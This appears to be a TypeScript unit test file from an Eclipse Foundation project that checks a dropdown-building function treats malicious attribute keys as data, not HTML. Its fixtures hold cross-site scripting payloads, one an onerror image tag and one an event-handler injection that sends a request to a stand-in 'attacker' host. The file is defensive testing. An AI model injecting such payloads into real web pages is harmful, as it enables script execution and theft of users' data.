/*
 * Copyright (c) 2026 Contributors to the Eclipse Foundation
 *
 * See the NOTICE file(s) distributed with this work for additional
 * information regarding copyright ownership.
 *
 * This program and the accompanying materials are made available under the
 * terms of the Eclipse Public License 2.0 which is available at
 * http://www.eclipse.org/legal/epl-2.0
 *
 * SPDX-License-Identifier: EPL-2.0
 */
import { FilterType, Term } from '../../modules/utils/basicFilters';
import { addDropDownEntry } from '../../modules/utils/dropDown';

/**
 * Minimal stand-in for DOM elements (the tests run in the "node" environment). Assigning HTML via "innerHTML" or
 * "outerHTML" fails the test, as dropdown entries must never be built from HTML strings.
 */
class FakeElement {
  readonly tagName: string;
  readonly children: FakeElement[] = [];
  readonly classes: string[] = [];
  readonly classList = {add: (...names: string[]) => this.classes.push(...names)};
  readonly dataset: Record<string, string> = {};
  textContent = '';

  constructor(tagName: string) {
    this.tagName = tagName;
  }

  set innerHTML(html: string) {
    throw new Error(`innerHTML must not be used, got: ${html}`);
  }

  set outerHTML(html: string) {
    throw new Error(`outerHTML must not be used, got: ${html}`);
  }

  appendChild(child: FakeElement) {
    this.children.push(child);
    return child;
  }
}

const XSS_KEY = 'x\'><img src=x onerror=window.__pwned=1>';

function newTarget(): HTMLUListElement {
  return new FakeElement('ul') as unknown as HTMLUListElement;
}

function onlyEntryOf(target: HTMLUListElement): FakeElement {
  const ul = target as unknown as FakeElement;
  expect(ul.children).toHaveLength(1);
  const li = ul.children[0];
  expect(li.tagName).toBe('li');
  expect(li.children).toHaveLength(1);
  return li.children[0];
}

let previousDocument: any;

beforeAll(() => {
  previousDocument = (globalThis as any).document;
  (globalThis as any).document = {createElement: (tagName: string) => new FakeElement(tagName)};
});

afterAll(() => {
  (globalThis as any).document = previousDocument;
});

describe('addDropDownEntry', () => {

  test('keeps a value built from a malicious attribute key as data and does not parse it as HTML', () => {
    const term = new Term(FilterType.PROP_LIKE, `/attributes/${XSS_KEY}`, '_context.path', 'Path');
    const target = newTarget();

    addDropDownEntry(target, term.toString(), false, JSON.stringify(term));

    const entry = onlyEntryOf(target);
    expect(entry.tagName).toBe('a');
    expect(entry.classes).toEqual(['dropdown-item']);
    expect(entry.children).toHaveLength(0);
    expect(entry.dataset.value).toBe(JSON.stringify(term));
    expect(Term.fromJSON(JSON.parse(entry.dataset.value))).toEqual(term);
  });

  test('keeps a value with an attribute injection without angle brackets and with HTML entities as data', () => {
    // closes the single-quoted attribute with "'" only and adds an event handler; "/" is not allowed in attribute
    // keys, so "//" is written as HTML entities which an HTML parser would decode
    const key = 'x\' onmouseover=\'window.__xss=1;(new Image).src=`http:&#47;&#47;attacker&#47;c?u=`&#47;&#47;';
    const term = new Term(FilterType.PROP_LIKE, `/attributes/${key}`, '_context.path', 'Path');
    const target = newTarget();

    addDropDownEntry(target, term.toString(), false, JSON.stringify(term));

    const entry = onlyEntryOf(target);
    expect(entry.children).toHaveLength(0);
    expect(entry.dataset).toEqual({value: JSON.stringify(term)});
    expect(entry.dataset.value).toContain('&#47;&#47;');
    expect(Term.fromJSON(JSON.parse(entry.dataset.value))).toEqual(term);
    expect(entry.textContent).toBe(term.toString());
  });

  test('shows a label containing HTML as text', () => {
    const target = newTarget();

    addDropDownEntry(target, `Path~/attributes/${XSS_KEY}`);

    const entry = onlyEntryOf(target);
    expect(entry.textContent).toBe(`Path~/attributes/${XSS_KEY}`);
    expect(entry.children).toHaveLength(0);
  });

  test('adds a header without data value', () => {
    const target = newTarget();

    addDropDownEntry(target, 'Saved message templates', true);

    const entry = onlyEntryOf(target);
    expect(entry.tagName).toBe('h6');
    expect(entry.classes).toEqual(['dropdown-header']);
    expect(entry.textContent).toBe('Saved message templates');
    expect(entry.dataset).not.toHaveProperty('value');
  });

  test('adds no data value for an item without value', () => {
    const target = newTarget();

    addDropDownEntry(target, 'my template');

    const entry = onlyEntryOf(target);
    expect(entry.textContent).toBe('my template');
    expect(entry.dataset).not.toHaveProperty('value');
  });

  test('keeps an empty value and unicode labels unchanged', () => {
    const target = newTarget();

    addDropDownEntry(target, 'Pfad: /attributes/temperatur-°C-ü-✓', false, '');

    const entry = onlyEntryOf(target);
    expect(entry.textContent).toBe('Pfad: /attributes/temperatur-°C-ü-✓');
    expect(entry.dataset.value).toBe('');
  });
});
